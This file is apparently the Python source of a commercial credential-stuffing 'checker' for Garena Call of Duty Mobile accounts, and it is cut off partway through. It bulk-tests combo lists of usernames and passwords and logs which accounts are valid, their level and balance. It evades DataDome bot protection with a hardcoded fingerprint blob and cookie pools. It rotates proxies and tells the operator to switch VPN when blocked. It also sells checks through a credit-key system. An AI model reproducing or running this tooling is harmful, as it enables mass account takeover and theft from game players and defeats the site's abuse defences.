#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Garena CODM Checker — single file, credit-managed.

Env vars:
    CHECKER_USER          identify current user (defaults to OS username)
    ADMIN_USERS           comma-separated admin usernames (also DB flag)
    CREDITS_PER_CHECK     credits charged per account (default 1)
    DB_PATH               sqlite path (default checker.db)
    PROXIES_FILE          proxy list (default proxies.txt)
    CHECKER_USER          current user id

Files read from cwd:
    seeds.txt, fresh_cookie.txt   datadome pool (fresh_cookie also harvested to)
    banned_cookies.txt            auto-appended
    proxies.txt                   one proxy per line
    jspl.txt                      optional override for datadome JSPL blob

CLI:
    python checker.py                       interactive menu
    python checker.py check user:pass       single check
    python checker.py bulk Combo/file.txt   bulk check
    python checker.py gen 100 5             admin: mint 5 keys × 100 credits
    python checker.py redeem KEY            claim credits
    python checker.py me                    show credits + stats
    python checker.py users                 admin: list users
    python checker.py stats                 admin: global stats
"""
from __future__ import annotations

import hashlib
import json
import os
import random
import re
import secrets
import sqlite3
import sys
import threading
import time
import urllib.parse
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

import requests
from Crypto.Cipher import AES
from urllib3.util.retry import Retry

if os.name == 'nt':
    os.system('')

# ── ANSI ────────────────────────────────────────────────────────────────
G = '\033[92m'; R = '\033[91m'; Y = '\033[93m'; C = '\033[96m'
D = '\033[2m';  B = '\033[1m';  M = '\033[95m'; X = '\033[0m'

# ── config ──────────────────────────────────────────────────────────────
APP_ID                = '10100'
DEFAULT_THREADS       = 15
INNER_RETRIES         = 8
OUTER_RETRIES         = 5
IP_WAIT_SECONDS       = 45
IP_CHECK_INTERVAL     = 3
IP_SERVICES           = (
    'https://api.ipify.org',
    'https://icanhazip.com',
    'https://ident.me',
    'https://checkip.amazonaws.com',
)
FOUR03_THRESHOLD      = 3
IN_FLIGHT_MULT        = 4
PRELOGIN_MIN_INTERVAL = 0.10
IP_DEAD_THRESHOLD     = 3
RUN_WIDE_403_CAP      = 80

CREDITS_PER_CHECK     = int(os.getenv('CREDITS_PER_CHECK', '1'))
DB_PATH               = os.getenv('DB_PATH', 'checker.db')
PROXIES_FILE          = os.getenv('PROXIES_FILE', 'proxies.txt')


def _current_user() -> str:
    u = os.getenv('CHECKER_USER', '').strip()
    if not u:
        u = (os.getenv('USER') or os.getenv('USERNAME') or 'default').strip()
    return u.lower() or 'default'


def _load_admins() -> set:
    raw = os.getenv('ADMIN_USERS', '8621676055')
    return {x.strip().lower() for x in raw.split(',') if x.strip()}


ADMIN_USERS = _load_admins()


MSDK_UA = (
    "Mozilla/5.0 (Linux; Android 15; Lenovo TB-9707F Build/AP3A.240905.015.A2; wv) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/144.0.7559.59 "
    "Mobile Safari/537.36; GarenaMSDK/5.12.1(Lenovo TB-9707F ;Android 15;en;us;)"
)
MSDK_SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Android WebView";v="144"'

_JSPL_FALLBACK = (
    "uhk7aBw8V8QkzKqkD7oowSyHXYy8ZX7MmiUVrKaorg4WGvVIeIUSbulWtdOJ-PUEdBXKeo0f3jFGgmzdlB85r2RTWFz9fVv5sihqWKKaYJ6CqD-x5zgp4GOG3qoJiFhGN4kuNWqswcZLbrpRGv_O6e2sAwpgKZ7UoEV71CS52-nzpUt2jfpFIwctsv3plEmyMubajP6vKWqxE6fF4kkWUvI8q9dzm6A5lBucuHv8D4ZIT-WHjjpgX1Q0FQkkEIjmpzHUxJ0DRxcPKRuxAUzAO6pONT5WAHDO1jKmP3X2um9tUpE2TL7uq4RFr39BXU1iVX-cCHBf_sW242UicatUznsEPvwDhgbbd7b3t1CWZ4bekhZNAa92m1_keFZXckvIVqAvC4nT35Ir9pKHWXIa15NRSZqUG32SVsipj9JUkNEStxCDYJqzBY-UMZeuXHIJdTitf1f0bndipuAe6bgF7yqCi7hIjD-PpV-L5RbW6i8HMiaxCiECXJUA6tebiecmDc1SZrhTDhWyD_jTwxjfveNNWKAsQH8EQ7G0xiD97wfxfNp7F2cdEcYj84ncOMT5BuhwIjhb8PwcPdu_bTVWbvSB6AgR0SJVShMjcVNKz9z2ol1m-lFkIMA78dlk-xqMBQa-P4V-UPqIwLHUsbhf4NP_CbSh49dkO2ul_jp3X-ZprX00HWUschukkHYxwuUd9ppO8L8dnaYVIFCltePBoWFTgaxjYrQEjuFbiy9uhMagFkGiLpt0JtBL0sGKM2JClV-KbTqDPix1hrTDU2LO20NFh6g8s3v42ix4zE6bqdijVO61jFYv2pZUJPGS6eTcKcLGbBwD1NYsI1aZ2OotVwX5i1udmlSjm3q_-7aguTeAWzmqZk36jUOrccoTnwAwDbRfpNqZU6gLVQs-xLYJhHCos3vGFCS-Ku4URj5fTmoZhdxqMViI-IaGQrEJ3qsEfuvi-ch9owf37yzu97gNduNAt0bhlHkE2BE05Yc-lcbcewv8yKp4F4G7ff-AlM3mejP6yhxvHuNqUXjLD-mXJ2axxVSfFep_Vh74lNGhTXbT4D_DfDohQonHT8U2Anml_5zsR8KFzVZRXn4HIbQcR_5E8PKijaoIU3OEhmjzMRledTIFLWD8gxruwMBMbgxFI11DxuwuIiCP4QFSMd9qItvv2lW5HXUN3tqdBf6ioXgCR1wkmZxwpXfbNrwovhZ9_58OvnplHBRFIj78DWKM5p2p83rXSpx6rH203gKthaI8XFJUBKtZZeW4TQB1fNaC_GCmw52cSPx7JdlP4JJkg43F8AXGcoQdGWmTLw_5aEH_glk2iFlH3UR6Q63h3a9CU6s6RcIDahxwRsx_GDmE-3yOuZ_aofpbq0gdZpfXf3lbRkUXPf52U-IMzWzFXTn23wzoauduqCFqomiuRr1lcInJQlZBk3n0gZRD_gA4MvKLChl8TAMbZfkqW56PIt1EAuKqFXzCfMtQa5fCdZ7NGrxhZ0iFedp446I9yP_GOjkNixwwLxSan4mmKLD9I4EZKves6_g4I0eFuFRep7MGKUrTbCc6CG4zB646VRJDN55PJqeJYA_H1yNQXOWfCyJHW3fK2G4u2CLbMyrHVw5ZCb_J2ScgqYRVKOUfGH31suG6mabkIonirhCf4qXfSUCwYeXL2L-Ka_EF28BSSO4tR6qnd8rHlZZvPQRrHuMuqthMkJxr7aW4GQUoewBYuQUienYbIIGv_Q86h2VA-kR_ibFE769ky5ALj2SPGBc_l0jSlhLGEO5ZX4UK_tVoREYH7Abn2pjhwnRGuvVGbTqb78yLLmhGSdgrIPAQLhkgoe-g9LSS0RoqNrrN3ffHDZ3mHIqI5MePIhmtI9ImH6mYk7tiqPvFLab6mvoTWTngVNe6bq51TxeHB1-Mnxe__4progZdJQndsIeSjyLkSGi2gDSH1tDCf3F4esSy-3YG1eZ3LG8pFbO9f3qS-lM0HQh2uKUa-Fa1ZvbHqXZkR46-_pIZpxai7QDm2EuwiR60p6e03FLIIn8DVM20KPsJp3KQlDhVP72sXewVMOVnedyiNT-XDhjJM7vqXetag8ctk9eXhKi3UTqj_PBK4mjQ-wSJ5REb2cwRW07jS_cxqcGTQOt7kgFHLoEWqFQ1qG2UJF2wjGR8MZ5oaUu6TTmQQBw1Pvu8qJEWTBMLcjTkP1VPse_YOuh_LggYMhZlPBLVnFRaOeMqV2Wd23ZAUxuwbjuY876AKFaUDS151nUdl8Asis9bN_ab7GNZ7OL3MaJ8vx7t6QerZUSuKY_ORWTw0Tlehb9VWmPNQRToNuZ6APk0ebEo2WHEdYewnKLwOvYG4ylIp12xYf2E1m1-3ajQHeUjGB__JpzADPIZsk654YNwPTyhINRDlSxOtCKKs0NOqM7i45ZLn9qDOjMIB-HQpKJsAxNFGCwGVqGd5X_ZOlotWW8jjZQ-57Wc3EiFqNM9aBB7FwBq6IeMOaqDNosY0EpLgJNUPC5zK8wX09BfqaUnsxE_Z-kYW639gJBIhyhCEbumEkV5-ZS4cXaO80n56XyMr8ZB4mSmTfYgg_n45xSvx07i1bZmfxT3YeQ8786d3lK3qMzlz828Og8L5-r7WqIQ5xAf00SBJ5aFuqXaunYMDUxMaF6Pku07heHKz66bAmdZL_6MYVbF3nfJhJWKrHIFa5yYK-KckQ2fwlpbKxitHDFrs0uUVSarjFrDS2cU8SDNUWMaT81waYXhX4FKV6fSjiJqIeiCKHHkkHHoAEkAAaVfZExm1sUvYickmv6w-hnpyhS1FOv4tFP2TcB1wuKhdpDuKKOxDMu4Qlps_ln88cYVUcrIyamgWr2hGwbho5T5_wuyaGD7LC63GV621TIxJ_P2TH5-dbtb26JF25CBGvu6bnJOXeRUBfUaJ9e2ZVs9iCvef0wvjQmGuHKOTfpTKhb6Mc2QV2wk7US-29PYUNS44_ivf272Acf2Zu4wtSedVWGEH0od9MiWEzdkW2n1pZK_zXPt-3cu3Jql7mF_yyRuKQfMfIMyiRnzIbnTKSOUxkRAnXPqP8tuDx--GUtMjwbnuK73qEB7oNcGCkrWIRifDskzeixKidgiNigmMrRjyqpTY5JzLm_ve5vVk-TyzAwmRwLvhANV4XxYjceRTau5XJLv3DjyxcbNZrzAv1KqMtwEdbCI3WJPkmnRe0vII9ipRgFJRZgX7qOOOHtJgKqv34suqJeJG9wRHujcmGr3ac1LhhWcfpDwWKgEPCvajN7o1XRFAt3JPPaXLclHCNZQD42O1-KieWNYscwhh0O1x8ozs5kx_JkmseBN3PH-VfehO38OgJnIh0EaHHjNxk25O04Y3pE46qOc3Xjrod7Z9zDA5EpjZZ2qP6-sYiGw0CDijEQ95w_EfF7EeZUwxGO1t0oIRp6XqrwG1D4FE_vTW84oJIW-jHPRUfK8HzGUyLJQWvsxxJgObltbdveTkynGZAarATYYprb6WEEULjJLjatZ2KTT3jJLBlAJ2RsbKLODGNgdoILt1gdxeyp-hBgOtPdINpbeTBXeK5uevKYM9z_jvctNj3m-dy03Xz6xKd0ZWT55Kobr1TyddHokG_lJDFFeZYjeHu9u7JWv2fYjpls1BAp8_paDg66fS6bJ_DjpMuqY1SchS0Ce0SmFuu9UcxGYVkeCox47zEMxFqTYNIfCVlIonJBu1SLs1_t4CgS1bLsbCrxCie6gnwYlj9x1NN-gwpzKTMowcH9mjJmEmhX_4s6f6tWU3CNNHZXESdtMqbZ8favw1y2_yQ8-gCoVF3iCMAJI5xCTyyWrM9Mir_DczIKoc4nGP4NWZ2ATyI01OB6Z2ZcbrndXeKsPUXqII8-OYwW3gJxGFOlOPFfq2CAldYjyzP9r5VLYbGQnelUtvE9GWSwfYYYPD_p3BAFs3GQ57ndvkxcTA8BtzXMdPucKaNmJIJi1IvbA4dnjAGqAyhlpeesEHHwG5hK7LAvMfbFtNiBjltzAPGjYwqxidr3bL-ANw08woJR8j9Tq7ENDXbqsi77YHI95srjtah_l4aiCT4zUvdT8e41Z3EsS2dCVG8MuPge5j93H7-Okcau8_-QwzeaW59wZfHfhlNOFgH177W0iFjnjSnA8UWZZ2KdIX9KbsgLUGBrN5U2WT4zjXuh9CbHvxGwpc2YpAKx-FCh1AJUTJzeHuphB7pUIni5ePV5KuCewwyEnXu5BaJbmR3g8YkoXbH9xjXnLy2KgS_OqBhyMt0xwwx7yBac7bPSCnVyZ2qduoGY9O3qZp7IvQ1QsW3ibNch33k8oAZLRjOS_UlfnPeVe3ALGIw2sZOY-06b3cGt9xTqDjDdrGBPuPGVF0y3YEHpVoK5K7KFTubDB_Y8rsdvWane0xkoDoF8M8gq_1E_Wr09TAndPx2lvKVoTLXPgQCH_eNzIds9Ec_I_SdiydIXmSVcv3w7PQyAtmhsK7Ga06gujlMHKri1zK1cDbPJdxeFHW7Bfwnn6Upbij9qHjF4mHYjgHn_zWVQxh4BBnkYsnBtapQOYEfO0MnX8eXhcidk5BeCTk4RC0fKSEp8-2DuDGPdpkHHtEKibkw64Mc41MJ4Tz1mAQKxaXbNa28snq1uonIzOi7P_mf5O6AEHfvN9ONc5oGg9wXcHsknNgICGEvnssQ8avliUyI9tkUxqrIyPn5aBdt2vQtDLKAucioT9bg"
)


def load_jspl() -> str:
    p = Path('jspl.txt')
    if p.exists():
        v = p.read_text(encoding='utf-8', errors='ignore').strip()
        if v:
            return v
    return _JSPL_FALLBACK


_JSPL = load_jspl()


def ip_prefix(ip: str) -> str:
    parts = ip.split('.')
    if len(parts) != 4:
        return ip
    return '.'.join(parts[:2]) + '.0.0'


# ── DB ──────────────────────────────────────────────────────────────────
_db_lock = threading.RLock()


def _db_connect() -> sqlite3.Connection:
    c = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=30)
    c.row_factory = sqlite3.Row
    c.execute('PRAGMA journal_mode=WAL')
    c.execute('PRAGMA synchronous=NORMAL')
    return c


def init_db() -> None:
    with _db_lock, _db_connect() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            user_id     TEXT PRIMARY KEY,
            credits     INTEGER NOT NULL DEFAULT 0,
            is_admin    INTEGER NOT NULL DEFAULT 0,
            created_at  INTEGER NOT NULL,
            last_seen   INTEGER NOT NULL
        );
        CREATE TABLE IF NOT EXISTS keys (
            key         TEXT PRIMARY KEY,
            credits     INTEGER NOT NULL,
            created_by  TEXT NOT NULL,
            created_at  INTEGER NOT NULL,
            redeemed_by TEXT,
            redeemed_at INTEGER,
            revoked     INTEGER NOT NULL DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS checks (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id     TEXT NOT NULL,
            account     TEXT NOT NULL,
            ok          INTEGER NOT NULL,
            has_codm    INTEGER NOT NULL,
            is_clean    INTEGER NOT NULL,
            codm_level  INTEGER NOT NULL,
            shell       INTEGER NOT NULL,
            country     TEXT,
            created_at  INTEGER NOT NULL
        );
        CREATE INDEX IF NOT EXISTS idx_checks_user ON checks(user_id);
        """)


def db_ensure_user(user_id: str) -> sqlite3.Row:
    now = int(time.time())
    flag = 1 if user_id in ADMIN_USERS else 0
    with _db_lock, _db_connect() as c:
        row = c.execute('SELECT * FROM users WHERE user_id=?', (user_id,)).fetchone()
        if row is None:
            c.execute(
                'INSERT INTO users(user_id, credits, is_admin, created_at, last_seen) VALUES(?,?,?,?,?)',
                (user_id, 0, flag, now, now),
            )
        else:
            c.execute(
                'UPDATE users SET last_seen=?, is_admin=? WHERE user_id=?',
                (now, flag if flag else row['is_admin'], user_id),
            )
        return c.execute('SELECT * FROM users WHERE user_id=?', (user_id,)).fetchone()


def db_get_user(user_id: str) -> Optional[sqlite3.Row]:
    with _db_lock, _db_connect() as c:
        return c.execute('SELECT * FROM users WHERE user_id=?', (user_id,)).fetchone()


def db_credits(user_id: str) -> int:
    row = db_get_user(user_id)
    return int(row['credits']) if row else 0


def db_add_credits(user_id: str, amount: int) -> None:
    with _db_lock, _db_connect() as c:
        c.execute('UPDATE users SET credits=credits+? WHERE user_id=?', (amount, user_id))


def db_take_credits(user_id: str, amount: int) -> bool:
    if amount <= 0:
        return True
    with _db_lock, _db_connect() as c:
        cur = c.execute(
            'UPDATE users SET credits=credits-? WHERE user_id=? AND credits>=?',
            (amount, user_id, amount),
        )
        return cur.rowcount > 0


def db_create_key(key: str, credits: int, creator: str) -> None:
    with _db_lock, _db_connect() as c:
        c.execute(
            'INSERT INTO keys(key, credits, created_by, created_at) VALUES(?,?,?,?)',
            (key, credits, creator, int(time.time())),
        )


def db_redeem_key(key: str, user_id: str) -> Optional[int]:
    now = int(time.time())
    with _db_lock, _db_connect() as c:
        row = c.execute(
            'SELECT credits, redeemed_by, revoked FROM keys WHERE key=?', (key,)
        ).fetchone()
        if not row or row['revoked'] or row['redeemed_by'] is not None:
            return None
        c.execute(
            'UPDATE keys SET redeemed_by=?, redeemed_at=? WHERE key=?',
            (user_id, now, key),
        )
        c.execute('UPDATE users SET credits=credits+? WHERE user_id=?',
                  (row['credits'], user_id))
        return int(row['credits'])


def db_revoke_key(key: str) -> bool:
    with _db_lock, _db_connect() as c:
        cur = c.execute(
            'UPDATE keys SET revoked=1 WHERE key=? AND redeemed_by IS NULL', (key,)
        )
        return cur.rowcount > 0


def db_log_check(user_id: str, account: str, ok: bool, info: Optional[dict]) -> None:
    with _db_lock, _db_connect() as c:
        c.execute(
            'INSERT INTO checks(user_id, account, ok, has_codm, is_clean, '
            'codm_level, shell, country, created_at) VALUES(?,?,?,?,?,?,?,?,?)',
            (
                user_id,
                account,
                1 if ok else 0,
                1 if (info and info.get('has_codm')) else 0,
                1 if (info and info.get('is_clean')) else 0,
                int(info.get('codm_level') or 0) if info else 0,
                int(info.get('shell') or 0) if info else 0,
                str(info.get('country') or '') if info else '',
                int(time.time()),
            ),
        )


def db_user_stats(user_id: str) -> Dict[str, int]:
    with _db_lock, _db_connect() as c:
        r = c.execute(
            'SELECT COUNT(*) AS total, SUM(ok) AS ok, SUM(has_codm) AS codm, '
            'SUM(is_clean) AS clean, MAX(codm_level) AS max_lv '
            'FROM checks WHERE user_id=?', (user_id,)
        ).fetchone()
        return {
            'total': int(r['total'] or 0),
            'ok': int(r['ok'] or 0),
            'codm': int(r['codm'] or 0),
            'clean': int(r['clean'] or 0),
            'max_lv': int(r['max_lv'] or 0),
        }


def db_all_users(limit: int = 100) -> List[sqlite3.Row]:
    with _db_lock, _db_connect() as c:
        return c.execute(
            'SELECT user_id, credits, is_admin FROM users '
            'ORDER BY last_seen DESC LIMIT ?', (limit,)
        ).fetchall()


def db_global_stats() -> Dict[str, int]:
    with _db_lock, _db_connect() as c:
        users = c.execute('SELECT COUNT(*) FROM users').fetchone()[0]
        keys_total = c.execute('SELECT COUNT(*) FROM keys').fetchone()[0]
        keys_live = c.execute(
            'SELECT COUNT(*) FROM keys WHERE redeemed_by IS NULL AND revoked=0'
        ).fetchone()[0]
        keys_used = c.execute(
            'SELECT COUNT(*) FROM keys WHERE redeemed_by IS NOT NULL'
        ).fetchone()[0]
        total_checks = c.execute('SELECT COUNT(*) FROM checks').fetchone()[0]
        codm = c.execute('SELECT COUNT(*) FROM checks WHERE has_codm=1').fetchone()[0]
        clean = c.execute('SELECT COUNT(*) FROM checks WHERE is_clean=1').fetchone()[0]
        today = int(time.time()) - 86400
        checks_24h = c.execute(
            'SELECT COUNT(*) FROM checks WHERE created_at>=?', (today,)
        ).fetchone()[0]
    return {
        'users': int(users or 0), 'keys_total': int(keys_total or 0),
        'keys_live': int(keys_live or 0), 'keys_used': int(keys_used or 0),
        'total_checks': int(total_checks or 0), 'codm': int(codm or 0),
        'clean': int(clean or 0), 'checks_24h': int(checks_24h or 0),
    }


def is_admin(user: str) -> bool:
    if user in ADMIN_USERS:
        return True
    row = db_get_user(user)
    return bool(row and row['is_admin'])


def gen_key() -> str:
    return 'CODM-' + secrets.token_hex(6).upper()


# ── CookieManager (verbatim from codm.py) ──────────────────────────────
def extract_dd(raw: str) -> str:
    if not raw:
        return ''
    s = raw.strip()
    for sep in (';', '|'):
        if sep in s:
            for piece in s.split(sep):
                piece = piece.strip()
                if piece.startswith('datadome='):
                    return piece.split('=', 1)[1].strip()
    if s.startswith('datadome='):
        return s.split('=', 1)[1].strip()
    return s


def applyck(session, cookie_str: str) -> None:
    session.cookies.clear()
    if not cookie_str:
        return
    s = cookie_str.strip()
    pairs = []
    if '|' in s:
        for piece in s.split('|'):
            piece = piece.strip()
            if not piece or '=' not in piece:
                continue
            k, v = piece.split('=', 1)
            k, v = k.strip(), v.strip()
            if k:
                pairs.append((k, v))
    if not pairs:
        for piece in s.split(';'):
            piece = piece.strip()
            if not piece or '=' not in piece:
                continue
            try:
                k, v = piece.split('=', 1)
                pairs.append((k.strip(), v.strip()))
            except ValueError:
                pass
    for k, v in pairs:
        if not k or not v:
            continue
        if k == 'ga':
            session.cookies.set('_ga', v, domain='.garena.com')
        elif k.startswith('ga_') and not k.startswith('_ga'):
            session.cookies.set('_' + k, v, domain='.garena.com')
        else:
            session.cookies.set(k, v, domain='.garena.com')


def init_ga(session) -> None:
    now = int(time.time())
    rid = random.randint(10 ** 9, 10 ** 10 - 1)
    for name, value in {
        '_ga': f'GA1.1.{rid}.{now}',
        '_ga_XB5PSHEQB4': f'GS2.1.s{now}$o1$g0$t{now}$j53$l0$h0',
        '_ga_1M7M9L6VPX': f'GS2.1.s{now}$o6$g0$t{now}$j60$l0$h0',
    }.items():
        session.cookies.set(name, value, domain='.garena.com')


def set_dd(session, dd: str) -> None:
    if not dd:
        return
    session.cookies.set('datadome', dd, domain='.garena.com')


class CookieManager:
    SEEDS_FILES   = ('seeds.txt', 'fresh_cookie.txt')
    BANNED_FILE   = 'banned_cookies.txt'
    HARVEST_FILE  = 'fresh_cookie.txt'
    SOFT_FAIL_TTL = 60

    def __init__(self):
        self._lock = threading.Lock()
        self._live: List[str] = []
        self._banned: set = set()
        self._soft_fails: Dict[str, float] = {}
        self._load_banned()
        self._load_live()

    def _load_banned(self) -> None:
        p = Path(self.BANNED_FILE)
        if not p.exists():
            return
        for line in p.read_text(encoding='utf-8', errors='ignore').splitlines():
            v = extract_dd(line)
            if v:
                self._banned.add(v)

    def _load_live(self) -> None:
        seen = set(self._banned)
        for fname in self.SEEDS_FILES:
            p = Path(fname)
            if not p.exists():
                continue
            for line in p.read_text(encoding='utf-8', errors='ignore').splitlines():
                line = line.strip()
                if not line or line.startswith('#'):
                    continue
                v = extract_dd(line)
                if v and v not in seen:
                    seen.add(v)
                    self._live.append(v)

    def size(self) -> int:
        with self._lock:
            return len(self._live)

    def _alive(self, now: float) -> List[str]:
        return [c for c in self._live if self._soft_fails.get(c, 0) < now]

    def pick(self, exclude: Optional[str] = None) -> Optional[str]:
        with self._lock:
            pool = self._alive(time.time())
            if exclude:
                pool = [c for c in pool if c != exclude]
            if not pool:
                pool = [c for c in self._live if c != exclude]
            if not pool:
                return None
            return random.choice(pool)

    pick_fresh = pick

    def ban(self, dd: str) -> None:
        if not dd:
            return
        with self._lock:
            self._banned.add(dd)
            self._live = [x for x in self._live if x != dd]
            self._soft_fails.pop(dd, None)
        try:
            with open(self.BANNED_FILE, 'a', encoding='utf-8') as f:
                f.write(dd + '\n')
        except OSError:
            pass

    def report_soft_fail(self, dd: str) -> None:
        if not dd:
            return
        with self._lock:
            self._soft_fails[dd] = time.time() + self.SOFT_FAIL_TTL

    def harvest(self, dd: str) -> None:
        if not dd:
            return
        with self._lock:
            if dd in self._banned or dd in self._live:
                return
            self._live.append(dd)
        try:
            with open(self.HARVEST_FILE, 'a', encoding='utf-8') as f:
                f.write(dd + '\n')
        except OSError:
            pass


# ── ProxyManager (verbatim from codm.py) ───────────────────────────────
class ProxyManager:
    def __init__(self, file: str = PROXIES_FILE,
                 cooldown: int = 300, max_fails: int = 5):
        self._proxies: List[str] = []
        self._i = 0
        self._health: Dict[str, dict] = {}
        self._lock = threading.Lock()
        self._cooldown = cooldown
        self._max_fails = max_fails
        p = Path(file)
        if p.exists():
            for line in p.read_text(encoding='utf-8', errors='ignore').splitlines():
                line = line.strip()
                if not line or line.startswith('#'):
                    continue
                url = self._normalize(line)
                if url:
                    self._proxies.append(url)

    @staticmethod
    def _normalize(raw: str) -> Optional[str]:
        if re.match(r'^(https?|socks[45])://', raw, re.I):
            return raw
        if '@' in raw:
            return 'http://' + raw
        parts = raw.split(':')
        if len(parts) == 2 and parts[1].isdigit():
            return f'http://{parts[0]}:{parts[1]}'
        if len(parts) == 4:
            a, b, c, d = parts
            if b.isdigit():
                host, port, user, pw = a, b, c, d
            elif d.isdigit():
                user, pw, host, port = a, b, c, d
            else:
                return None
            return (f'http://{urllib.parse.quote(user, safe="-._~")}:'
                    f'{urllib.parse.quote(pw, safe="-._~")}@{host}:{port}')
        return None

    def loaded(self) -> bool:
        return bool(self._proxies)

    def size(self) -> int:
        return len(self._proxies)

    def next(self) -> Optional[dict]:
        if not self._proxies:
            return None
        with self._lock:
            now = time.time()
            for _ in range(len(self._proxies)):
                p = self._proxies[self._i % len(self._proxies)]
                self._i += 1
                if self._health.get(p, {}).get('cooldown_until', 0) < now:
                    return {'http': p, 'https': p}
            p = self._proxies[self._i % len(self._proxies)]
            self._i += 1
            return {'http': p, 'https': p}

    def report_failure(self, proxy_url: Optional[str]) -> None:
        if not proxy_url:
            return
        with self._lock:
            e = self._health.setdefault(proxy_url, {'fails': 0, 'cooldown_until': 0})
            e['fails'] += 1
            if e['fails'] >= self._max_fails:
                e['cooldown_until'] = time.time() + self._cooldown
                e['fails'] = 0


def _current_proxy(session) -> Optional[str]:
    if not session.proxies:
        return None
    return session.proxies.get('http') or session.proxies.get('https')


# ── DataDome fetch + IP wait (verbatim from codm.py) ────────────────────
_DD_HEADERS = {
    'host': 'datadome.garena.com',
    'sec-ch-ua-platform': '"Android"',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                  '(KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36',
    'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
    'content-type': 'application/x-www-form-urlencoded',
    'sec-ch-ua-mobile': '?1',
    'accept': '*/*',
    'origin': 'https://account.garena.com',
    'sec-fetch-site': 'same-site',
    'sec-fetch-mode': 'cors',
    'sec-fetch-dest': 'empty',
    'referer': 'https://account.garena.com/',
    'accept-language': 'en-US,en;q=0.9',
    'priority': 'u=1, i',
}


def fetch_dd(session) -> Optional[str]:
    payload = {
        'jspl': _JSPL,
        'eventCounters': '[]',
        'jsType': 'ch',
        'cid': 'ISkde2yWEsap_rca8kFx8KRU7KyOv16N2yKK8zLXVO1Y2Xa2i_akWInfmy~dIlJBLQcPaZq6tXXCwXC4FIo1dLi2ZUonhelNtFSZoyIsDdmX0uxT1InMizbY4~zZh3jJ',
        'ddk': 'AE3F04AD3F0D3A462481A337485081',
        'Referer': 'https://account.garena.com/',
        'request': '/',
        'responsePage': 'origin',
        'ddv': '5.6.6',
    }
    body = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in payload.items())
    try:
        r = session.post('https://datadome.garena.com/js/',
                         headers=_DD_HEADERS, data=body, timeout=6)
        r.raise_for_status()
        j = r.json()
        if j.get('status') == 200 and 'cookie' in j:
            cs = j['cookie']
            if '=' in cs and ';' in cs:
                return cs.split(';')[0].split('=', 1)[1]
            return cs
    except Exception:
        return None
    return None


def get_current_ip() -> Optional[str]:
    for url in IP_SERVICES:
        try:
            r = requests.get(url, timeout=6)
            if r.status_code == 200:
                ip = r.text.strip()
                if ip and '.' in ip:
                    return ip
        except Exception:
            continue
    return None


_IP_WAIT_LOCK   = threading.Lock()
_IP_WAIT_ACTIVE = False
_IP_WAIT_EVENT  = threading.Event()
_IP_WAIT_RESULT: Dict[str, str] = {'status': 'none'}
_IP_LOG_LOCK    = threading.Lock()


def _ip_log(msg: str) -> None:
    with _IP_LOG_LOCK:
        print(msg)


def wait_for_ip_change() -> str:
    global _IP_WAIT_ACTIVE
    with _IP_WAIT_LOCK:
        if _IP_WAIT_ACTIVE:
            _IP_WAIT_EVENT.wait(timeout=IP_WAIT_SECONDS + 15)
            return _IP_WAIT_RESULT.get('status', 'timeout')
        _IP_WAIT_ACTIVE = True
        _IP_WAIT_EVENT.clear()
        _IP_WAIT_RESULT['status'] = 'running'
    try:
        orig = get_current_ip()
        if not orig:
            _ip_log('\n  ⚠ IP BLOCKED — cannot detect outbound IP.\n')
            _IP_WAIT_RESULT['status'] = 'no_ip'
            return 'no_ip'
        orig16 = ip_prefix(orig)
        _ip_log(f'\n  ⚠ IP BLOCKED — current {orig}  (flip VPN now, '
                f'waiting up to {IP_WAIT_SECONDS}s)…')
        start = time.time()
        while time.time() - start < IP_WAIT_SECONDS:
            time.sleep(IP_CHECK_INTERVAL)
            cur = get_current_ip()
            if cur and cur != orig:
                if ip_prefix(cur) == orig16:
                    _ip_log(f'  ⚠ IP flipped {orig} → {cur}  SAME /16  '
                            f'(VPN provider range is burned)')
                    _IP_WAIT_RESULT['status'] = 'cosmetic'
                    return 'cosmetic'
                _ip_log(f'  ✔ IP changed {orig} → {cur}\n')
                _IP_WAIT_RESULT['status'] = 'changed'
                return 'changed'
        _ip_log('  ✖ No IP change within window.\n')
        _IP_WAIT_RESULT['status'] = 'timeout'
        return 'timeout'
    finally:
        with _IP_WAIT_LOCK:
            _IP_WAIT_ACTIVE = False
        _IP_WAIT_EVENT.set()


class DataDomeManager:
    def __init__(self):
        self.current_datadome: Optional[str] = None
        self._403_attempts = 0
        self._lock = threading.Lock()

    def set_datadome(self, dd: str) -> None:
        if dd:
            self.current_datadome = dd

    def get_datadome(self) -> Optional[str]:
        return self.current_datadome

    def clear_datadome(self) -> None:
        self.current_datadome = None

    def reset_403(self) -> None:
        with self._lock:
            self._403_attempts = 0

    def clear_session_datadome(self, session) -> None:
        try:
            if 'datadome' in session.cookies:
                del session.cookies['datadome']
        except Exception:
            pass

    def handle_403(self) -> str:
        with self._lock:
            self._403_attempts += 1
            n = self._403_attempts
        if n < FOUR03_THRESHOLD:
            return 'retry'
        result = wait_for_ip_change()
        with self._lock:
            self._403_attempts = 0
        if result == 'changed':
            self.clear_datadome()
            return 'ip_changed'
        if result == 'cosmetic':
            return 'ip_cosmetic'
        if result == 'no_ip':
            return 'ip_unknown'
        return 'ip_timeout'


# ── global rate limit + 403 counters ───────────────────────────────────
_RL_LOCK = threading.Lock()
_RL_NEXT = [0.0]


def _rate_limit() -> None:
    with _RL_LOCK:
        now = time.time()
        if now < _RL_NEXT[0]:
            wait = _RL_NEXT[0] - now
            _RL_NEXT[0] += PRELOGIN_MIN_INTERVAL
            sleep_now = wait
        else:
            _RL_NEXT[0] = now + PRELOGIN_MIN_INTERVAL
            sleep_now = 0.0
    if sleep_now > 0:
        time.sleep(sleep_now)


_403_LOCK   = threading.Lock()
_403_CONSEC = [0]
_403_BREAK  = [False]


def _note_403() -> bool:
    with _403_LOCK:
        _403_CONSEC[0] += 1
